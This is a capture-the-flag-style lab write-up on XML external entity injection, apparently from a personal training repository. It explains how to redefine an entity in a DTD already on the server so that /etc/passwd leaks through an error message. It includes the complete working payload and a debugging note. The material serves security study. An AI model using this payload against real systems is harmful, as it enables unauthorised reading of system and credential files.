# Lab 9 — XXE: Exploiting XXE to retrieve data by repurposing a local DTD

**Level:** EXPERT | **Status:** Solved

## No outbound network access at all

Every previous blind lab ([3](./lab-03.md)–[6](./lab-06.md)) relied on reaching something external — Burp Collaborator, or a DTD hosted on the exploit server. This lab's server has **no outbound network access whatsoever**. Self-hosting a malicious DTD isn't an option.

## Technique: repurpose a DTD already on the filesystem

Instead of hosting your own DTD, repurpose one already present on the server. GNOME-based systems commonly ship a DTD at `/usr/share/yelp/dtd/docbookx.dtd`, containing a harmless entity called `ISOamso`.

Per the XML spec, when an entity is declared more than once, the *first* declaration wins. So declaring a malicious `ISOamso` **before** referencing the real local DTD file causes the local DTD's own (later, harmless) redefinition to be silently ignored — the malicious one stays in effect:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
'>
%local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

This reuses the exact error-message exfiltration chain from [Lab 6](./lab-06.md) — a bogus file path forces a `FileNotFoundException` whose text echoes the leaked file content — just relocated inside a redefined local-DTD entity instead of a self-hosted external one.

## Mistake hit

Initially wrote the two trigger references as `&#x25; eval;` and `&#x25; error;` — with a space between the escaped `%` and the entity name. A parameter entity **reference** (`%name;`) requires no space between `%` and the name (unlike a **declaration**, `<!ENTITY % name ...>`, which requires one). The stray spaces produced the error: `"The entity name must immediately follow the '%' in the parameter entity reference."` Fixed by removing the spaces (`&#x25;eval;` / `&#x25;error;`). It then fired correctly, leaking the full `/etc/passwd` contents inside the `FileNotFoundException` text.

## General lesson

When a target has zero outbound network access — no self-hosted DTD, no OOB channel possible at all — check for DTDs already present on the local filesystem. Common desktop-environment packages (GNOME's `docbookx.dtd` being the classic example) ship entities that can be redefined and repurposed, because XML's "first declaration wins" rule lets an attacker's early declaration silently override whatever the legitimate local DTD defines later.

Also worth remembering: parameter entity *references* and *declarations* have different, easy-to-confuse whitespace rules — a reference is strict (no space after `%`), a declaration is not (space required).

---

[← Lab 8](./lab-08.md) · [All XXE labs](./README.md)

---

## XXE topic complete — 9/9 labs

This was the final lab in the XXE injection topic. All nine labs, from basic file-read through blind out-of-band techniques to this EXPERT-level local-DTD repurposing, are documented in this directory. See the [topic README](./README.md) for the full list and cross-cutting lessons.
